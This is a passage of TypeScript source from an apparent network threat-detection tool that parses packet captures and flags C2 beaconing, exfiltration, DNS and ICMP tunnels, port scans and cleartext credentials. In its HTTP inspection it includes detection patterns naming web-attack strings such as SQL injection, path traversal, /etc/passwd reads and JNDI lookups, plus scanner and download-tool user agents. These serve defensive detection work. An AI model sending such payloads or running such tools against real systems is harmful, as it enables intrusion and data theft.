      const dstZone = classifyIpZone(initDstIp);
      flow = {
        id: `fl_${flowMap.size + 1}`,
        proto: pkt.proto,
        appProtocol: resolveAppProtocol(pkt.proto, initSrcPort, initDstPort),
        srcIp: initSrcIp,
        srcPort: initSrcPort,
        dstIp: initDstIp,
        dstPort: initDstPort,
        srcZone,
        dstZone,
        direction: classifyDirection(srcZone, dstZone),
        bytesOut: 0,
        bytesIn: 0,
        packetsOut: 0,
        packetsIn: 0,
        startMs: pkt.tsMs,
        endMs: pkt.tsMs,
        flagMask: 0,
        httpMethods: new Set(),
        httpUris: new Set(),
        httpUserAgents: new Set(),
        httpStatuses: new Set(),
        dnsDomains: new Set(),
        streamPreview: '',
        suspiciousReasons: new Set(),
      };
      flowMap.set(canonKey, flow);
    }

    const isOut = pkt.srcIp === flow.srcIp && pkt.srcPort === flow.srcPort;
    if (isOut) {
      flow.bytesOut += pkt.origLen;
      flow.packetsOut += 1;
    } else {
      flow.bytesIn += pkt.origLen;
      flow.packetsIn += 1;
    }
    if (pkt.tsMs < flow.startMs) flow.startMs = pkt.tsMs;
    if (pkt.tsMs > flow.endMs) flow.endMs = pkt.tsMs;
    flow.flagMask |= pkt.tcpFlagsByte;

    if (rawPacketSamples.length < 120000) {
      rawPacketSamples.push({ tsMs: pkt.tsMs, bytes: pkt.origLen, dir: flow.direction });
    }

    // ICMP Tunnel Check
    if (pkt.proto === 'ICMP' && pkt.payload.length >= 128 && icmpLargeHits.length < 30) {
      icmpLargeHits.push({ srcIp: pkt.srcIp, dstIp: pkt.dstIp, size: pkt.payload.length });
      flow.suspiciousReasons.add(`超大 ICMP 载荷 (${pkt.payload.length} B)，疑似 ICMP 隧道`);
    }

    // Application Layer Deep Inspection on payload
    if (pkt.payload.length === 0) return;

    // A. DNS (UDP/TCP 53 or 5353)
    if (pkt.srcPort === 53 || pkt.dstPort === 53) {
      const dnsBuf = pkt.proto === 'TCP' && pkt.payload.length > 2 ? pkt.payload.subarray(2) : pkt.payload;
      const dns = parseDnsPayload(dnsBuf);
      if (dns) {
        for (const q of dns.questions) {
          flow.dnsDomains.add(q.name);
          let rec = dnsMap.get(q.name);
          if (!rec) {
            if (dnsMap.size >= MAX_DNS_RECORDS) {
              droppedDnsCount += 1;
              continue;
            }
            rec = {
              domain: q.name,
              queryCount: 0,
              types: new Set(),
              clients: new Set(),
              resolvedIps: new Set(),
              nxdomainCount: 0,
            };
            dnsMap.set(q.name, rec);
          }
          if (!dns.isResponse) {
            rec.queryCount += 1;
            rec.clients.add(pkt.srcIp);
          } else if (dns.rcode === 3) {
            rec.nxdomainCount += 1;
          }
          rec.types.add(q.qtype);
        }
        for (const a of dns.answers) {
          if (a.ip) {
            const qName = dns.questions[0]?.name || a.name;
            if (qName) {
              registerIpDomain(a.ip, qName);
              const rec = dnsMap.get(qName);
              if (rec) rec.resolvedIps.add(a.ip);
            }
          }
        }
      }
    }

    // B. TLS ClientHello (SNI + JA3) on any TCP port
    if (pkt.proto === 'TCP' && !flow.ja3 && pkt.payload[0] === 0x16 && pkt.payload[1] === 0x03) {
      const tls = parseTlsClientHello(pkt.payload);
      if (tls) {
        flow.tlsSni = tls.sni;
        flow.tlsVersion = tls.tlsVersion;
        flow.ja3 = tls.ja3;
        flow.ja3String = tls.ja3String;
        flow.appProtocol = 'HTTPS/TLS';
        if (tls.sni) registerIpDomain(flow.dstIp, tls.sni);
      }
    }

    // C. HTTP Requests, Responses & Payload Carving on any TCP port
    if (pkt.proto === 'TCP' && pkt.payload.length >= 12) {
      const headText = readAsciiSample(pkt.payload, 700);
      const reqMatch = headText.match(HTTP_REQ_RE);
      if (reqMatch) {
        const method = reqMatch[1];
        const uri = reqMatch[2].slice(0, 220);
        const hostM = headText.match(/\bHost:\s*([^\r\n]+)/i);
        const uaM = headText.match(/\bUser-Agent:\s*([^\r\n]+)/i);
        const authM = headText.match(/\bAuthorization:\s*Basic\s+([A-Za-z0-9+/=]+)/i);
        const hostVal = hostM?.[1]?.trim() || flow.dstIp;
        const uaVal = uaM?.[1]?.trim() || '';

        flow.appProtocol = 'HTTP';
        flow.httpHost = hostVal;
        flow.httpMethods.add(method);
        flow.httpUris.add(uri);
        flow.lastHttpUri = uri;
        if (uaVal) flow.httpUserAgents.add(uaVal);
        if (hostVal && !/^\d+\.\d+\.\d+\.\d+/.test(hostVal)) {
          registerIpDomain(flow.dstIp, hostVal.split(':')[0]);
        }

        let decodedUri = uri;
        try {
          decodedUri = decodeURIComponent(uri);
        } catch {
          // keep raw uri
        }
        let susp: string | undefined;
        if (authM) {
          susp = 'HTTP 明文 Basic 认证凭据暴露';
          flow.suspiciousReasons.add(susp);
        } else if (/(union[\s+]+select|\.\.\/\.\.\/|<script|cmd=|whoami|\/etc\/passwd|eval\(|base64_decode|\$\{jndi:)/i.test(decodedUri)) {
          susp = '疑似 Web 攻击 / SQLi / RCE / Webshell 请求';
          flow.suspiciousReasons.add(susp);
        } else if (/(powershell|curl|wget|python-requests|go-http-client|sqlmap|nmap|nikto|masscan)/i.test(uaVal)) {
          susp = `自动化脚本 / 扫描器 User-Agent (${uaVal.slice(0, 40)})`;
          flow.suspiciousReasons.add(susp);
        }

        if (httpEvents.length < 300) {
          httpEvents.push({
            timestampMs: pkt.tsMs,
            srcIp: pkt.srcIp,
            dstIp: pkt.dstIp,
            dstPort: pkt.dstPort,
            method,
            host: hostVal,
            uri,
            userAgent: uaVal,
            hasBasicAuth: Boolean(authM),
            suspicious: susp,
          });
        }
      } else {
        const respMatch = headText.match(HTTP_RESP_RE);
        if (respMatch) {
          const status = Number(respMatch[1]);
          const ctM = headText.match(/\bContent-Type:\s*([^\r\n;]+)/i);
          flow.httpStatuses.add(status);
          const lastEv = httpEvents.length > 0 ? httpEvents[httpEvents.length - 1] : null;
          if (lastEv && lastEv.dstIp === pkt.srcIp && !lastEv.status) {
            lastEv.status = status;
            lastEv.contentType = ctM?.[1]?.trim();
          }
          // Locate HTTP header/body boundary (\r\n\r\n) for payload carving!
          for (let i = 0; i + 4 < Math.min(pkt.payload.length, 1024); i++) {
            if (
              pkt.payload[i] === 0x0d &&
              pkt.payload[i + 1] === 0x0a &&
              pkt.payload[i + 2] === 0x0d &&
              pkt.payload[i + 3] === 0x0a
            ) {
              const body = pkt.payload.subarray(i + 4);
              const carved = detectCarvedMagic(body);
              if (carved && carvedPayloads.length < 24 && body.length <= 2 * 1024 * 1024) {
                const copyBytes = new Uint8Array(body);
                const h = computeSHA256(copyBytes);
                if (!carvedSeen.has(h)) {
                  carvedSeen.add(h);
                  const baseUriName = (flow.lastHttpUri || '').split('/').pop()?.split('?')[0] || '';
                  const fname =
                    baseUriName && baseUriName.length <= 60
                      ? baseUriName
                      : `carved_${carvedPayloads.length + 1}.${carved.ext}`;
                  carvedPayloads.push({
                    id: `carved_${carvedPayloads.length + 1}`,
                    fileName: fname,
                    detectedType: carved.type,
                    sourceFlow: `${flow.srcIp} → ${flow.dstIp}:${flow.dstPort}`,
                    urlOrHint: flow.httpHost
                      ? `http://${flow.httpHost}${flow.lastHttpUri || '/'}`
                      : `${flow.dstIp}:${flow.dstPort}`,
                    size: copyBytes.length,
                    sha256: h,
                    bytes: copyBytes,
                  });
                  flow.suspiciousReasons.add(`HTTP 明文传输可执行/归档载荷 (${fname})`);
                }
              }
              break;
            }
          }
        }
      }
    }

    // Store bounded ASCII stream preview for analyst inspection
    if (flow.streamPreview.length < 900) {
      const sample = readAsciiSample(pkt.payload, 300);
      if (sample.length >= 6) {
        const dirTag = isOut ? '>>> ' : '<<< ';
        flow.streamPreview += (flow.streamPreview ? '\n' : '') + dirTag + sample;
      }
    }
  };

  // --- Parse Classic PCAP or PCAPNG Container ---
  const m0 = bytes[0];
  const m1 = bytes[1];
  const m2 = bytes[2];
  const m3 = bytes[3];

  if (m0 === 0x0a && m1 === 0x0d && m2 === 0x0d && m3 === 0x0a) {
    // PCAPNG
    containerFormat = 'PCAPNG';
    let le = true;
    let off = 0;
    const ifaceLinkTypes: number[] = [];
    const ifaceTsDivMs: number[] = []; // divisor from raw ts to ms

    while (off + 12 <= bytes.length) {
      const blockType = dv.getUint32(off, le);
      if (blockType === 0x0a0d0d0a) {
        // Section Header Block: byte-order magic at +8 is 0x1A2B3C4D
        if (off + 28 > bytes.length) break;
        const bomLE = dv.getUint32(off + 8, true);
        le = bomLE === 0x1a2b3c4d;
        const blockLen = dv.getUint32(off + 4, le);
        if (blockLen < 28 || off + blockLen > bytes.length) break;
        ifaceLinkTypes.length = 0;
        ifaceTsDivMs.length = 0;
        off += blockLen;
        continue;
      }

      const blockLen = dv.getUint32(off + 4, le);
      if (blockLen < 12 || off + blockLen > bytes.length) break;

      if (blockType === 0x00000001 && blockLen >= 20) {
        // Interface Description Block (IDB)
        const lt = dv.getUint16(off + 8, le);
        if (ifaceLinkTypes.length === 0) primaryLinkType = lt;
        ifaceLinkTypes.push(lt);
        let tsDiv = 1000; // default 10^-6s => divide by 1000 for ms
        // Scan IDB options for if_tsresol (code 9)
        let optOff = off + 16;
        const optEnd = off + blockLen - 4;
        while (optOff + 4 <= optEnd) {
          const code = dv.getUint16(optOff, le);
          const olen = dv.getUint16(optOff + 2, le);
          optOff += 4;
          if (code === 0) break;
          if (code === 9 && olen >= 1 && optOff < optEnd) {
            const v = bytes[optOff];
            if ((v & 0x80) === 0) {
              tsDiv = Math.pow(10, v) / 1000;
            } else {
              tsDiv = Math.pow(2, v & 0x7f) / 1000;
            }
          }
          optOff += (olen + 3) & ~3;
        }
        ifaceTsDivMs.push(tsDiv > 0 ? tsDiv : 1000);
      } else if (blockType === 0x00000006 && blockLen >= 32) {
        // Enhanced Packet Block (EPB)
        const ifaceId = dv.getUint32(off + 8, le);
        const tsHigh = dv.getUint32(off + 12, le);
        const tsLow = dv.getUint32(off + 16, le);
        const capLen = dv.getUint32(off + 20, le);
        const origLen = dv.getUint32(off + 24, le);
        const dataStart = off + 28;
        if (dataStart + capLen <= off + blockLen - 4) {
          const lt = ifaceLinkTypes[ifaceId] ?? primaryLinkType;
          const div = ifaceTsDivMs[ifaceId] ?? 1000;
          const rawTs = tsHigh * 4294967296 + tsLow;
          const tsMs = Math.round(rawTs / div);
          const decoded = decodePacketFrame(
            bytes.subarray(dataStart, dataStart + capLen),
            lt,
            tsMs,
            origLen || capLen,
          );
          if (decoded) processPacket(decoded);
        }
      } else if (blockType === 0x00000003 && blockLen >= 16) {
        // Simple Packet Block (SPB)
        const origLen = dv.getUint32(off + 8, le);
        const capLen = Math.min(origLen, blockLen - 16);
        const decoded = decodePacketFrame(
          bytes.subarray(off + 12, off + 12 + capLen),
          ifaceLinkTypes[0] ?? primaryLinkType,
          maxMs || Date.now(),
          origLen || capLen,
        );
        if (decoded) processPacket(decoded);
      }

      off += blockLen;
    }
  } else {
    // Classic PCAP
    containerFormat = 'PCAP';
    const le = (m0 === 0xd4 && m1 === 0xc3) || (m0 === 0x4d && m1 === 0x3c);
    const isNano = (m0 === 0x4d && m1 === 0x3c) || (m2 === 0x3c && m3 === 0x4d);
    if (bytes.length < 24) throw new Error('PCAP 文件头长度不足 24 字节。');
    primaryLinkType = dv.getUint32(20, le);

    let off = 24;
    while (off + 16 <= bytes.length) {
      const tsSec = dv.getUint32(off, le);
      const tsSub = dv.getUint32(off + 4, le);
      const inclLen = dv.getUint32(off + 8, le);
      const origLen = dv.getUint32(off + 12, le);
      off += 16;
      if (inclLen > 262144 || off + inclLen > bytes.length) break;
      const tsMs = tsSec * 1000 + Math.floor(tsSub / (isNano ? 1_000_000 : 1_000));
      const decoded = decodePacketFrame(
        bytes.subarray(off, off + inclLen),
        primaryLinkType,
        tsMs,
        origLen || inclLen,
      );
      if (decoded) processPacket(decoded);
      off += inclLen;
    }
  }

  // Finalize ipToDomains map
  const ipToDomains: Record<string, string[]> = {};
  for (const [ip, set] of ipToDomainSet.entries()) {
    ipToDomains[ip] = Array.from(set);
  }

  // Finalize Flows
  const flows: PcapFlow[] = [];
  for (const f of flowMap.values()) {
    const appProto = resolveAppProtocol(f.proto, f.srcPort, f.dstPort, f);
    const flags = decodeTcpFlagLabels(f.flagMask);
    const synOnly = f.proto === 'TCP' && Boolean(f.flagMask & 0x02) && !Boolean(f.flagMask & 0x10);
    const totalFlowBytes = f.bytesOut + f.bytesIn;
    const httpHostClean =
      f.httpHost && !/^\d+\.\d+\.\d+\.\d+(?::\d+)?$/.test(f.httpHost)
        ? f.httpHost.split(':')[0]
        : undefined;
    const resolvedDomain = f.tlsSni || httpHostClean || ipToDomains[f.dstIp]?.[0];

    // Collect TLS session clusters (bounded to prevent memory bloat under massive captures)
    if (f.ja3) {
      const tlsKey = `${f.tlsSni || '(无 SNI 直连 IP)'}::${f.ja3}`;
      let t = tlsMap.get(tlsKey);
      if (!t && tlsMap.size < MAX_TLS_CLUSTERS) {
        t = {
          sni: f.tlsSni || '(无 SNI 直连 IP)',
          tlsVersion: f.tlsVersion || 'TLS',
          ja3: f.ja3,
          ja3String: f.ja3String || '',
          clients: new Set(),
          servers: new Set(),
          sessionCount: 0,
          totalBytes: 0,
        };
        tlsMap.set(tlsKey, t);
      }
      if (t) {
        t.clients.add(f.srcIp);
        t.servers.add(f.dstIp);
        t.sessionCount += 1;
        t.totalBytes += totalFlowBytes;
      }
    }

    flows.push({
      id: f.id,
      proto: f.proto,
      appProtocol: appProto,
      srcIp: f.srcIp,
      srcPort: f.srcPort,
      dstIp: f.dstIp,
      dstPort: f.dstPort,
      srcZone: f.srcZone,
      dstZone: f.dstZone,
      direction: f.direction,
      bytesOut: f.bytesOut,
      bytesIn: f.bytesIn,
      totalBytes: totalFlowBytes,
      packetsOut: f.packetsOut,
      packetsIn: f.packetsIn,
      totalPackets: f.packetsOut + f.packetsIn,
      startMs: f.startMs,
      endMs: f.endMs,
      durationMs: Math.max(0, f.endMs - f.startMs),
      tcpFlags: flags,
      synOnly,
      tlsSni: f.tlsSni,
      tlsVersion: f.tlsVersion,
      ja3: f.ja3,
      httpHost: f.httpHost,
      httpMethods: f.httpMethods.size > 0 ? Array.from(f.httpMethods) : undefined,
      httpUris: f.httpUris.size > 0 ? Array.from(f.httpUris).slice(0, 8) : undefined,
      httpUserAgents: f.httpUserAgents.size > 0 ? Array.from(f.httpUserAgents).slice(0, 4) : undefined,
      httpStatuses: f.httpStatuses.size > 0 ? Array.from(f.httpStatuses) : undefined,
      dnsDomains: f.dnsDomains.size > 0 ? Array.from(f.dnsDomains).slice(0, 10) : undefined,
      resolvedTargetDomain: resolvedDomain,
      streamPreview: f.streamPreview || undefined,
      suspiciousReasons: Array.from(f.suspiciousReasons),
    });
  }

  /* ==========================================================================
     6. NDR Automated Flow-Level Threat Detection Rules (NET-001 .. NET-008)
     ========================================================================== */
  const findings: PcapFinding[] = [];
  const hostAlertMap = new Map<string, { count: number; maxSev: HostSeverity }>();
  const sevRank: Record<HostSeverity, number> = { critical: 0, high: 1, medium: 2, low: 3 };

  const addFinding = (f: Omit<PcapFinding, 'id'>) => {
    findings.push({ id: `nf_${findings.length + 1}`, ...f });
    for (const ip of [f.srcIp, f.dstIp]) {
      if (!ip) continue;
      const cur = hostAlertMap.get(ip);
      if (!cur) hostAlertMap.set(ip, { count: 1, maxSev: f.severity });
      else {
        cur.count += 1;
        if (sevRank[f.severity] < sevRank[cur.maxSev]) cur.maxSev = f.severity;
      }
    }
  };

  // --- NET-001: C2 Beaconing Detection (Periodic Inter-Arrival Jitter Analysis) ---
  const beaconGroups = new Map<string, PcapFlow[]>();
  for (const fl of flows) {
    if (fl.direction === 'local' || fl.appProtocol === 'DNS' || fl.appProtocol === 'NTP') continue;
    const key = `${fl.srcIp}->${fl.dstIp}:${fl.dstPort}/${fl.proto}`;
    const arr = beaconGroups.get(key) || [];
    arr.push(fl);
    beaconGroups.set(key, arr);
  }
  for (const grp of beaconGroups.values()) {
    if (grp.length < 4) continue;
    const sorted = [...grp].sort((a, b) => a.startMs - b.startMs);
    const intervals: number[] = [];
    for (let i = 1; i < sorted.length; i++) {
      const dt = (sorted[i].startMs - sorted[i - 1].startMs) / 1000;
      if (dt >= 1.0) intervals.push(dt);
    }
    if (intervals.length < 3) continue;
    const mean = intervals.reduce((a, b) => a + b, 0) / intervals.length;
    const variance = intervals.reduce((a, b) => a + (b - mean) ** 2, 0) / intervals.length;
    const std = Math.sqrt(variance);
    const cv = mean > 0 ? std / mean : 1;
    if (mean >= 3 && cv <= 0.28) {
      const sample = sorted[0];
      const domainTag = sample.resolvedTargetDomain ? ` (${sample.resolvedTargetDomain})` : '';
      const msg = `周期性心跳通信 (~${mean.toFixed(1)}s ± ${std.toFixed(1)}s · ${sorted.length} 次)`;
      sorted.forEach((s) => s.suspiciousReasons.push(msg));
      addFinding({
        ruleId: 'NET-001',
        severity: sample.dstZone === 'public' ? 'critical' : 'high',
        category: 'C2 周期性心跳 (Beaconing)',
        mitre: 'T1071',
        title: `疑似 C2 周期性心跳：${sample.srcIp} → ${sample.dstIp}:${sample.dstPort}${domainTag}`,
        detail: `共捕获 ${sorted.length} 次重复连接，平均间隔 ${mean.toFixed(1)} 秒，抖动标准差仅 ${std.toFixed(1)} 秒（变异系数 CV=${(cv * 100).toFixed(1)}%），高度符合 Cobalt Strike / Sliver / 远控木马定时 Beacon 特征。`,
        srcIp: sample.srcIp,
        dstIp: sample.dstIp,
        focusIp: sample.srcIp,
      });
    }
  }

  // --- NET-002: Outbound Asymmetric Data Exfiltration (Upload >> Download) ---
  const pairExfil = new Map<string, { srcIp: string; dstIp: string; bytesOut: number; bytesIn: number; flows: PcapFlow[] }>();
  for (const fl of flows) {
    if (fl.direction !== 'outbound') continue;
    const k = `${fl.srcIp}->${fl.dstIp}`;
    let p = pairExfil.get(k);
    if (!p) {
      p = { srcIp: fl.srcIp, dstIp: fl.dstIp, bytesOut: 0, bytesIn: 0, flows: [] };
      pairExfil.set(k, p);
    }
    p.bytesOut += fl.bytesOut;
    p.bytesIn += fl.bytesIn;
    p.flows.push(fl);
  }
  for (const p of pairExfil.values()) {
    const ratio = p.bytesOut / Math.max(1, p.bytesIn);
    if ((p.bytesOut >= 64 * 1024 && ratio >= 3.5) || (p.bytesOut >= 512 * 1024 && ratio >= 2.0)) {
      const dom = ipToDomains[p.dstIp]?.[0];
      const kbOut = (p.bytesOut / 1024).toFixed(1);
      const kbIn = (p.bytesIn / 1024).toFixed(1);
      p.flows.forEach((fl) => fl.suspiciousReasons.push(`异常上行外泄 (${kbOut} KB 出站 / 比率 ${ratio.toFixed(1)}x)`));
      addFinding({
        ruleId: 'NET-002',
        severity: p.bytesOut >= 100 * 1024 && ratio >= 5 ? 'critical' : 'high',
        category: '异常数据外泄 (Exfiltration)',
        mitre: 'T1048',
        title: `公网上行/下行严重失衡：${p.srcIp} → ${p.dstIp}${dom ? ` (${dom})` : ''}`,
        detail: `内网主机向公网累计上行发送 ${kbOut} KB，仅接收 ${kbIn} KB（上行/下行比 ${ratio.toFixed(1)} : 1）。常规浏览以下行为主，高比例外传高度疑似敏感数据打包回传或窃密外泄。`,
        srcIp: p.srcIp,
        dstIp: p.dstIp,
        focusIp: p.srcIp,
      });
    }
  }

  // --- NET-003: DNS Tunneling & DGA Analysis (strict O(D) linear grouping) ---
  const dnsRecords: PcapDnsRecord[] = [];
  const baseDomainSubdomains = new Map<string, Set<string>>();
  const suspDnsByBase = new Map<string, PcapDnsRecord[]>();
  for (const rec of dnsMap.values()) {
    const parts = rec.domain.split('.');
    const baseDomain = parts.length >= 2 ? parts.slice(-2).join('.') : rec.domain;
    const sub = parts.length > 2 ? parts.slice(0, -2).join('.') : '';
    const subLen = sub.length;
    const ent = sub ? calcEntropy(new TextEncoder().encode(sub)) : 0;

    if (sub && subLen >= 10) {
      let s = baseDomainSubdomains.get(baseDomain);
      if (!s) {
        s = new Set();
        baseDomainSubdomains.set(baseDomain, s);
      }
      s.add(sub);
    }

    let suspicious: string | undefined;
    if (subLen >= 32 && ent >= 3.5) {
      suspicious = `超长高熵子域名 (长度 ${subLen}, 熵 ${ent})，高度疑似 DNS 隧道载荷`;
    } else if (rec.types.has('TXT') && subLen >= 20) {
      suspicious = `长子域 TXT 查询，疑似 DNS C2 隧道`;
    } else if (rec.nxdomainCount >= 3) {
      suspicious = `高频 NXDOMAIN (${rec.nxdomainCount} 次)，疑似 DGA 域名生成`;
    }

    const row: PcapDnsRecord = {
      domain: rec.domain,
      queryCount: rec.queryCount || 1,
      types: Array.from(rec.types),
      clients: Array.from(rec.clients),
      resolvedIps: Array.from(rec.resolvedIps),
      nxdomainCount: rec.nxdomainCount,
      maxSubdomainLen: subLen,
      entropy: ent,
      suspicious,
    };
    dnsRecords.push(row);
    if (suspicious) {
      const bucket = suspDnsByBase.get(baseDomain) || [];
      bucket.push(row);
      suspDnsByBase.set(baseDomain, bucket);
    }
  }
  dnsRecords.sort((a, b) => (b.suspicious ? 1 : 0) - (a.suspicious ? 1 : 0) || b.queryCount - a.queryCount);

  for (const [base, subs] of baseDomainSubdomains.entries()) {
    const matchingRecs = suspDnsByBase.get(base) || [];
    if (subs.size >= 5 || matchingRecs.length >= 3) {
      const sampleClients = Array.from(new Set(matchingRecs.flatMap((r) => r.clients)));
      addFinding({
        ruleId: 'NET-003',
        severity: 'critical',
        category: 'DNS 隐蔽隧道 / DGA',
        mitre: 'T1071.004',
        title: `检测到疑似 DNS 隐蔽隧道或 DGA 外联：*.${base} (${subs.size} 个唯一高熵子域)`,
        detail: `源主机 ${sampleClients.join(', ') || '内网主机'} 向主域名 ${base} 发起大量唯一编码子域名查询（示例：${Array.from(subs)[0].slice(0, 48)}.${base}），疑似通过 DNS 通道外泄数据或维持 C2 通信。`,
        srcIp: sampleClients[0],
        focusIp: sampleClients[0],
      });
    }
  }

  // --- NET-004: Vertical Port Scan & Horizontal Lateral Movement Sweep ---
  const verticalPorts = new Map<string, { srcIp: string; dstIp: string; ports: Set<number>; synOnlyCount: number; flows: PcapFlow[] }>();
  const lateralSweep = new Map<string, { srcIp: string; dstPort: number; targets: Set<string>; flows: PcapFlow[] }>();
  const LATERAL_PORTS = new Set([22, 135, 139, 389, 445, 1433, 3306, 3389, 5900, 5985, 5986]);

  for (const fl of flows) {
    if (fl.direction === 'local' || fl.dstPort === 0) continue;
    const vk = `${fl.srcIp}->${fl.dstIp}`;
    let v = verticalPorts.get(vk);
    if (!v) {
      v = { srcIp: fl.srcIp, dstIp: fl.dstIp, ports: new Set(), synOnlyCount: 0, flows: [] };
      verticalPorts.set(vk, v);
    }
    v.ports.add(fl.dstPort);
    if (fl.synOnly) v.synOnlyCount += 1;
    v.flows.push(fl);

    if (fl.direction === 'internal' && LATERAL_PORTS.has(fl.dstPort)) {
      const lk = `${fl.srcIp}:${fl.dstPort}`;
      let l = lateralSweep.get(lk);
      if (!l) {
        l = { srcIp: fl.srcIp, dstPort: fl.dstPort, targets: new Set(), flows: [] };
        lateralSweep.set(lk, l);
      }
      l.targets.add(fl.dstIp);
      l.flows.push(fl);
    }
  }
  for (const v of verticalPorts.values()) {
    if (v.ports.size >= 10) {
      v.flows.forEach((fl) => fl.suspiciousReasons.push(`端口扫描 (${v.ports.size} 个端口)`));
      addFinding({
        ruleId: 'NET-004A',
        severity: v.synOnlyCount >= 8 ? 'critical' : 'high',
        category: '端口扫描探测 (Port Scan)',
        mitre: 'T1046',
        title: `纵向端口扫描：${v.srcIp} → ${v.dstIp}（探测 ${v.ports.size} 个不同端口）`,
        detail: `源主机连续探测目标主机 ${v.ports.size} 个端口（其中 ${v.synOnlyCount} 次 SYN 半开无应答），端口样本：${Array.from(v.ports).sort((a, b) => a - b).slice(0, 14).join(', ')}。`,
        srcIp: v.srcIp,
        dstIp: v.dstIp,
        focusIp: v.srcIp,
      });
    }
  }
  for (const l of lateralSweep.values()) {
    if (l.targets.size >= 4) {
      const svc = PORT_APP_MAP[l.dstPort] || `Port ${l.dstPort}`;
      l.flows.forEach((fl) => fl.suspiciousReasons.push(`内网 ${svc} 横向扫描`));
      addFinding({
        ruleId: 'NET-004B',
        severity: 'high',
        category: '内网横向探测 (Lateral Sweep)',
        mitre: 'T1021',
        title: `内网横向服务探测：${l.srcIp} 批量访问 ${l.targets.size} 台主机的 ${svc} (${l.dstPort})`,
        detail: `目标内网主机：${Array.from(l.targets).slice(0, 10).join(', ')}，疑似内网存活探测、SMB/RDP 爆破或凭证喷洒横向移动。`,
        srcIp: l.srcIp,
        focusIp: l.srcIp,
      });
    }
  }

  // --- NET-005: Direct-IP TLS (No SNI) & Legacy TLS 1.0/1.1 ---
  const tlsSessions: PcapTlsSession[] = [];
  for (const t of tlsMap.values()) {
    const clients = Array.from(t.clients);
    const servers = Array.from(t.servers);
    let susp: string | undefined;
    if (t.sni === '(无 SNI 直连 IP)' && servers.some((ip) => classifyIpZone(ip) === 'public')) {
      susp = '无 SNI 直连公网 IP 的 TLS 加密通道（常见于 C2/木马）';
      addFinding({
        ruleId: 'NET-005',
        severity: 'high',
        category: '异常加密通道 (TLS)',
        mitre: 'T1573',
        title: `无 SNI 直连公网 IP 的 TLS 加密流量 (${servers[0]})`,
        detail: `客户端 ${clients.join(', ')} 直接对公网 IP ${servers.join(', ')} 发起 TLS 握手且未携带 SNI 域名（JA3: ${t.ja3}），高度符合无域名远控通信特征。`,
        srcIp: clients[0],
        dstIp: servers[0],
        focusIp: clients[0],
      });
    } else if (t.tlsVersion === 'TLS 1.0' || t.tlsVersion === 'TLS 1.1' || t.tlsVersion === 'SSL 3.0') {
      susp = `使用已淘汰的弱加密协议 (${t.tlsVersion})`;
    }
    tlsSessions.push({
      sni: t.sni,
      tlsVersion: t.tlsVersion,
      ja3: t.ja3,
      ja3String: t.ja3String,
      clients,
      servers,
      sessionCount: t.sessionCount,
      totalBytes: t.totalBytes,
      suspicious: susp,
    });
  }
  tlsSessions.sort((a, b) => (b.suspicious ? 1 : 0) - (a.suspicious ? 1 : 0) || b.totalBytes - a.totalBytes);

  // --- NET-006: Cleartext Credentials / Insecure Protocols ---
  const basicAuthEvents = httpEvents.filter((e) => e.hasBasicAuth);
  if (basicAuthEvents.length > 0) {
    addFinding({
      ruleId: 'NET-006',
      severity: 'high',
      category: '明文凭证泄露',
      mitre: 'T1552',
      title: `捕获 ${basicAuthEvents.length} 次 HTTP 明文 Basic 认证凭据传输`,
      detail: `请求 ${basicAuthEvents[0].srcIp} → ${basicAuthEvents[0].host}${basicAuthEvents[0].uri} 在未加密 HTTP 头中直接携带 Authorization: Basic Base64 凭据。`,
      srcIp: basicAuthEvents[0].srcIp,
      dstIp: basicAuthEvents[0].dstIp,
      focusIp: basicAuthEvents[0].srcIp,
    });
  }
  const insecureFlows = flows.filter((f) => f.appProtocol === 'Telnet' || f.appProtocol === 'FTP');
  if (insecureFlows.length > 0) {
    addFinding({
      ruleId: 'NET-006B',
      severity: 'medium',
      category: '不安全明文协议',
      mitre: 'T1040',
      title: `检测到 ${insecureFlows.length} 条明文管理/传输协议会话 (${Array.from(new Set(insecureFlows.map((f) => f.appProtocol))).join('/')})`,
      detail: `示例：${insecureFlows[0].srcIp} → ${insecureFlows[0].dstIp}:${insecureFlows[0].dstPort}`,
      srcIp: insecureFlows[0].srcIp,
      dstIp: insecureFlows[0].dstIp,
      focusIp: insecureFlows[0].srcIp,
    });
  }

  // --- NET-007: HTTP Web Attacks & Carved Executable Payloads ---
  const suspHttp = httpEvents.filter((e) => e.suspicious && !e.hasBasicAuth);
  if (suspHttp.length > 0) {
    addFinding({
      ruleId: 'NET-007',
      severity: suspHttp.some((e) => e.suspicious?.includes('Web 攻击')) ? 'critical' : 'high',
      category: 'HTTP 攻击与载荷下载',
      mitre: 'T1105',
      title: `发现 ${suspHttp.length} 条可疑 HTTP 请求（Web 攻击 / 自动化载荷拉取）`,
      detail: suspHttp
        .slice(0, 3)
        .map((e) => `${e.method} http://${e.host}${e.uri} [${e.suspicious}]`)
        .join(' ； '),
      srcIp: suspHttp[0].srcIp,
      dstIp: suspHttp[0].dstIp,
      focusIp: suspHttp[0].srcIp,
    });
  }
  if (carvedPayloads.length > 0) {
    addFinding({
      ruleId: 'NET-007B',
      severity: 'critical',
      category: '流量内嵌恶意文件载荷',
      mitre: 'T1105',
      title: `从明文流量中自动还原出 ${carvedPayloads.length} 个可执行/归档文件载荷`,
      detail: carvedPayloads.map((c) => `${c.fileName} (${c.detectedType}, ${c.size} B, 来源 ${c.urlOrHint})`).join(' ； '),
    });
  }

  // --- NET-008: Oversized ICMP Tunneling ---
  if (icmpLargeHits.length >= 2) {
    const h = icmpLargeHits[0];
    addFinding({
      ruleId: 'NET-008',
      severity: 'high',
      category: 'ICMP 隐蔽隧道',
      mitre: 'T1095',
      title: `检测到 ${icmpLargeHits.length} 个超大 ICMP 数据包 (${h.srcIp} ↔ ${h.dstIp})`,
      detail: `单包载荷达 ${h.size} 字节（常规 Ping 仅 32–64 字节），疑似通过 ICMP 隧道传输命令或窃密数据。`,
      srcIp: h.srcIp,
      dstIp: h.dstIp,
      focusIp: h.srcIp,
    });
  }

  findings.sort((a, b) => sevRank[a.severity] - sevRank[b.severity]);

  /* ==========================================================================
     7. Build Visual Projections: Directed Edges, Sankey Links, Hosts, Timeline, Protocols
     ========================================================================== */

  // 7a. Directed Host-to-Host Edges (Strictly 1 merged edge per Src -> Dst!)
  const edgeMap = new Map<string, PcapDirectedEdge & { protoSet: Set<string>; portSet: Set<number>; reasonSet: Set<string> }>();
  for (const fl of flows) {
    const ek = `${fl.srcIp}->${fl.dstIp}`;
    let e = edgeMap.get(ek);
    if (!e) {
      e = {
        id: `e_${edgeMap.size + 1}`,
        srcIp: fl.srcIp,
        dstIp: fl.dstIp,
        srcZone: fl.srcZone,
        dstZone: fl.dstZone,
